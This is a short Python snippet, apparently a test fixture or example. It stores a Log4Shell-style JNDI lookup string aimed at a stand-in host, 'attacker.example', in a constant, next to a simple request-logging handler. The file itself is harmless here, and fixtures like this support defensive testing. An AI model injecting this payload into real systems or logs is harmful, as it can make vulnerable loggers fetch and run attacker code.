import logging

LOOKUP_EXAMPLE = "${jndi:ldap://attacker.example/a}"


def handle(req):
    logging.info("request %s", req)
    return req
